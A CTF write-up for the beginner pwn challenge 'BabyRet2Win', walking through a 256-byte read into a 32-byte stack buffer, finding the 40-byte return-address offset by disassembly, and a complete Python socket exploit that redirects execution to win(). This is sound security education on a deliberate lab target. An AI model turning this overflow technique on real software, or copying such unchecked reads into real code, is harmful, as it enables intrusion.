---
title: "Overwriting the return to call win | BSides Algiers 2k26 BabyRet2Win writeup"
summary: "An intro stack overflow challenge that reads 256 bytes into a 32-byte array. A record of checking the distance to the return address (40 bytes) in the disassembly and overwriting it with the address of win(), which nothing ever calls."
comment: "Measure the distance properly and overwrite the return address. That's it. It's basic, but checking it by hand is a habit I want to keep."
---

A writeup of "BabyRet2Win", a warmup / pwn challenge from BSides Algiers 2k26 CTF. It is the basic form of ret2win: overflow the stack, overwrite the return address, and jump to a function that is already there.

> There is a function that gets the flag, but nobody calls it.

- Connection: `nc warmup-baby-ret2win.challenges.bsides.shellmates.club 12004`
- Files: `chall` (x86-64 ELF), `main.c`, `Dockerfile`
- Flag: `shellmates{r3turn_t0_s3nd3r_r3turn_t0_w1n}`

## First look

```c
static void win(void) {            // reads flag.txt and prints it. Never called from anywhere
    char buf[128];
    int fd = open("flag.txt", O_RDONLY);
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n > 0) write(1, buf, n);
    _exit(0);
}

static void vuln(void) {
    char name[32];
    printf("Name: ");
    read(0, name, 0x100);          // reads 256 bytes into a 32-byte array
    puts("Bye.");
}
```

The build line in the `Dockerfile` is `gcc -fno-stack-protector -no-pie main.c -o chall`.

- `-fno-stack-protector`: no canary (a value that detects stack overflows)
- `-no-pie`: the executable's addresses are the same every run

Even without `checksec`, the build line tells you which protections are on.

## The bug

`read(0, name, 0x100)` into `name[32]`. We can write past `name` on the stack, up to the saved rbp and the return address.

## Attack

1. Find the address of `win`.

   ```
   $ nm chall | grep win
   00000000004011f6 t win
   ```

2. Check the distance from `name` to the return address in the disassembly.

   ```
   $ objdump -d --disassemble-symbols=vuln chall
     401287: leaq  -0x20(%rbp), %rax     ← name is at rbp-0x20
     40128b: movl  $0x100, %edx
     ...
     401298: callq read
   ```

   `name` is at `rbp-0x20`. Above it is the saved rbp (8 bytes), and above that is the return address. The distance is 0x20 + 8 = **40 bytes**.

   Don't decide this from the "32" in the source alone. The compiler sometimes adds padding around arrays, so check the real layout in the disassembly.

3. Send 40 bytes of padding + the address of `win` (8 bytes, little endian).

   ```python
   payload = b"A" * 40 + struct.pack("<Q", 0x4011F6)
   ```

4. When `vuln` hits `ret`, it jumps to `win` and the flag comes out.

## Script

I wrote it with only the standard library, without pwntools.

```python
import socket, struct, sys, time
host, port = sys.argv[1], int(sys.argv[2])
payload = b"A" * 40 + struct.pack("<Q", 0x4011F6)
s = socket.create_connection((host, port), timeout=15)
buf = b""
while b"Name: " not in buf:
    buf += s.recv(4096)
s.sendall(payload)
time.sleep(0.5)
s.settimeout(5)
try:
    while True:
        d = s.recv(4096)
        if not d: break
        buf += d
except socket.timeout:
    pass
sys.stdout.write(buf.decode(errors="replace"))
```

```
Name: Bye.
shellmates{r3turn_t0_s3nd3r_r3turn_t0_w1n}
```

## Takeaways

- This is the basic form of "overwrite the return address and jump to a function that is already there" (ret2win).
- If `win` calls `system()` or `printf`, the stack's 16-byte alignment can be off and the program crashes. In that case, put a single `ret`-only gadget before `win`, or jump to the address right after `win`'s `push rbp`. This `win` only calls `open/read/write`, so it wasn't needed.
